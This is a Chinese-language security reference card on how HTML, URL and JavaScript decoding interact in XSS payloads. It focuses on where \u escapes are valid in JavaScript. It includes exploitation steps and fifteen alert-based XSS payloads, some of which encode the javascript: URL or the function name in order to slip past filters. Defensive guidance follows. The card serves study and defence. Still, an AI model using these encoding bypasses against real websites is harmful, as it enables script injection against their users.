---
id: web-generic-xss-js-unicode-escape-scope-identifier-string-only
title: JS Unicode 转义的作用域边界：\u 只适用于标识符与字符串/正则/模板字面量，不能拼标点或数字，\u000a 在字符串内合法（XSS payload 编码判定）
type: scenario
domain: web
path: web/generic/xss
technique: js-unicode-escape-scope-identifier-string-only
tags:
- xss
- javascript
- unicode-escape
- encoding
- ecmascript
- identifier
- string-literal
- payload
- filter-bypass
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1284
  verified_at: '2026-12-15T03:16:57+08:00'
  notes: 已对照原文核对：15 个 payload 与判定、ECMA-262 Unicode 转义适用范围引文均一致；相关卡 decode-order 非同一链；未在浏览器实测执行。
url: /docs/web/generic/xss/web-generic-xss-js-unicode-escape-scope-identifier-string-only/
draft: false
kb_aliases:
- JS Unicode 转义 标识符
- u0027 引号转义不生效
- u0031u0032 不是数字
- \u000a 字符串换行 JS
- Unicode 转义不能用于数字
- ECMAScript unicode escape identifier
- unicode escape 标点 语法错误
---

## 一句话结论

ECMAScript 的 `\uXXXX` Unicode 转义只能出现在**标识符**、**字符串/正则/模板字面量**中，不能用来表示标点（字符串定界符 `'` `"`、括号 `(` `)`）或数字字面量：所以 `<script>\u0061\u006c\u0065\u0072\u0074(10);</script>` 会执行（alert 是标识符），而 `onclick="confirm('8\u0027);"` 与 `alert(\u0031\u0032)` 都因语法错误不执行（\u0031\u0032 不会组成数字 12）；反过来 `\u000a` 在 JS 字符串字面量内是合法换行符（与 Java 不同），`alert('14\u000a')` 可执行。配套的 HTML/URL 解码规则：属性与数据状态的 HTML 实体先解码（`&#39;` 可用），而 URL 协议名必须是 ASCII 不能被 percent 编码。

## 原理

- **绕不开的三段解码**：`href` 等 URL 属性走 HTML 解码 → URL 解码 → JS 解码；`onclick` 等事件属性走 HTML 解码 → 交给 JS；`<script>`/`<style>` 是 raw text 元素不做 HTML 解码；`<textarea>`/`<title>` 是 RCDATA 只做 HTML 解码不建元素（详见 [[web-generic-xss-decode-order-html-url-js-svg-entity]]）。
- **HTML 实体编码**（在数据状态/属性值/RCDATA 状态生效）：`&#x6a;` 解码为 `j`。所以 `<a href="&#x6a;...script:...">` 的协议名可用 HTML 实体写、但参数部分可再叠 URL 编码：HTML 解码后得到 `javascript:%61%6c...`，URL 模块认 `javascript` 协议后做 percent 解码，最后 JS 执行。
- **URL 编码**：WHATWG URL 规定 URL 的 scheme、username、password 必须是 ASCII 字符串。所以 `<a href="%6a%61%76%61%73%63%72%69%70%74:alert(1)">` 或 `javascript%3aalert(3)` 都无法识别出 `javascript:` 协议（编码失败，不执行）；而 `javascript:%61%6c%65%72%74%28%32%29` 协议名未编码、参数被 URL 解码 → 执行。
- **HTML 解码后的 `<` 不会重新起标签**：`<div>&#60;img src=x onerror=alert(4)&#62;</div>` 在数据状态把实体解码成文本字符，解析器不会因此进入标签开始状态 → 不创建 img 元素、不执行；RCDATA 的 `<textarea>&#60;script&#62;alert(5)&#60;/script&#62;</textarea>` 同理只显示文本。`<script>` raw text 中的 `&#97;lert(9);` 连 HTML 解码都没有 → 失败。
- **JS Unicode 转义的合法位置（关键边界）**：ECMA-262 规定 Unicode 转义可出现在 string literals、regular expression literals、template literals 和 identifiers 中（表述：*In string literals, regular expression literals, template literals and identifiers...*）。因此：
  - `<script>\u0061\u006c\u0065\u0072\u0074(10);</script>`：`alert` 是标识符，转义合法 → `alert(10)` 执行；
  - `<button onclick="confirm('8\u0027);">`：`'` 是要解码成语法定界符的标点，不能靠 `\u0027` 表示 → 语法错误，不执行；
  - `<script>\u0061\u006c\u0065\u0072\u0074(\u0031\u0032)</script>`：数字字面量不在允许位置，`\u0031\u0032` 不是数字 12（原文解读为解码成字符串、需要引号）→ 失败；`alert('13\u0027)` 同样是字符串/标点边界问题 → 失败。
- **`\u000a` 在字符串内是合法换行**：ECMAScript 与 Java 不同——Java 中 `\u000A` 会被提前当作行终止符；JS 中字符串字面量里出现的 Unicode 转义始终作为字面量内容，不终止字符串。所以 `alert('14\u000a')` 合法并执行。
- **描述整串的多层编码**：案例 15 把 `javascript:alert(15)` 整串做成 HTML 实体编码，HTML 解码后是 `javascript:%5c%75%30%30%36%31...`（`\u` 的百分号形式），URL 解码得到 `javascript:\u0061\u006c...`，再交给 JS 解码 → `alert(15)`。

## 触发条件

- 存在 XSS 注入点，防护为按字面/关键字过滤，或只做单一编码转义，未按输出上下文编码。
- 注入落在：属性中的 URL（`href`/`src`）、事件处理属性（`onclick` 等）、`<script>` 内、`<textarea>`/`<title>` 内、或数据状态。
- 需要判断“某个编码形态能否经对应解码器还原成可执行代码”时，用本节边界规则：HTML 实体只对 HTML 状态生效；URL percent 不能编码协议名；JS 的 `\u` 只能用在标识符/字符串/正则/模板字面量，不能用在数字与充当语法定界符的标点。

## 利用步骤

1. 判定上下文与解码顺序（HTML→URL→JS / HTML→JS / HTML only / JS only）。
2. 按上下文选择编码：
   - URL 属性链：协议名用 HTML 实体（`&#x6a;...`）编码，函数与参数可再叠 URL percent 编码，甚至 URL 层只编码 `\u` 的 `%5c%75...` 形；
   - 事件属性内 JS：用 HTML 实体 `&#39;` 表示引号（会先被 HTML 解码）；不要指望 `\u0027`；
   - `<script>` 内：只对标识符（函数名）用 `\uXXXX`；`(` `)` 数字必须保留原字符；
   - 字符串字面量内：`\u000a` 合法可用作换行。
3. 在目标浏览器验证执行（注意 CSP）。

## PoC

原文 15 个 payload 及判定（0=不执行，1=执行）：

```html
<!-- 1: URL 编码协议名 -> 不执行 -->
<a href="%6a%61%76%61%73%63%72%69%70%74:%61%6c%65%72%74%28%31%29"></a>
<!-- 2: HTML 实体协议名 + URL 编码参数 -> 执行 -->
<a href="&#x6a;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;:%61%6c%65%72%74%28%32%29"></a>
<!-- 3: URL 编码冒号 -> 不执行 -->
<a href="javascript%3aalert(3)"></a>
<!-- 4: 数据状态实体 -> 不执行 -->
<div>&#60;img src=x onerror=alert(4)&#62;</div>
<!-- 5/6: textarea RCDATA 实体 -> 不执行 -->
<textarea>&#60;script&#62;alert(5)&#60;/script&#62;</textarea>
<textarea><script>alert(6)</script></textarea>
<!-- 7: onclick 属性 HTML 实体 &#39; -> 执行 -->
<button onclick="confirm('7&#39;);">Button</button>
<!-- 8: onclick 内 Unicode 转义引号 -> 不执行 -->
<button onclick="confirm('8\u0027);">Button</button>
<!-- 9: script 内实体 -> 不执行 -->
<script>&#97;&#108;&#101;&#114;&#116&#40;&#57;&#41;&#59</script>
<!-- 10: script 内标识符 Unicode 转义 -> 执行 -->
<script>\u0061\u006c\u0065\u0072\u0074(10);</script>
<!-- 11: 括号不能 Unicode 转义 -> 不执行 -->
<script>\u0061\u006c\u0065\u0072\u0074\u0028\u0031\u0031\u0029</script>
<!-- 12: 数字不能 Unicode 转义 -> 不执行 -->
<script>\u0061\u006c\u0065\u0072\u0074(\u0031\u0032)</script>
<!-- 13: 字符串内 Unicode 转义引号 -> 不执行 -->
<script>alert('13\u0027)</script>
<!-- 14: 字符串内 \u000a 换行 -> 执行 -->
<script>alert('14\u000a')</script>
<!-- 15: 三层编码（HTML 实体 + URL 编码 Unicode + JS Unicode） -> 执行 -->
<a href="&#x6a;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3a;&#x25;&#x35;&#x63;&#x25;&#x37;&#x35;&#x25;&#x33;&#x30;&#x25;&#x33;&#x30;&#x25;&#x33;&#x36;&#x25;&#x33;&#x31;...&#x28;&#x31;&#x35;&#x29;"></a>
```

（案例 15 原文为整串 HTML 实体，HTML 解码得 `javascript:%5c%75%30%30%36%31%5c%75... (15)`，URL 解码得 `javascript:\u0061\u006c\u0065\u0072\u0074(15)`，JS 再解码为 `alert(15)`。）

## 变体与关联

- 浏览器三段解码顺序、RCDATA/raw text、SVG 外部元素切换 XML 解码的完整规则见 [[web-generic-xss-decode-order-html-url-js-svg-entity]]。
- 属性内实体引号逃逸见 [[web-generic-xss-apos-entity-attribute-js-breakout]]。
- 双层 HTML 实体/多轮 URL 解码绕过过滤见 [[web-generic-xss-double-html-entity-decode-before-filter-bypass]]、[[web-generic-xss-double-url-decode-settimeout-sink]]。

## 检测与防御

- 检测：WAF 对 `\uXXXX`（尤其出现在引号/括号/数字位点、或与 HTML 实体+percent 混用时）告警；输出侧上下文审计。
- 防御：按输出上下文做正确编码（HTML 属性/URL/JS 分别用对应 escaper，如 OWASP Encoder）；不要用“编码后看起来无害”当安全判定；拒绝把用户输入原样放进事件属性与 `<script>`；CSP 禁止内联脚本。
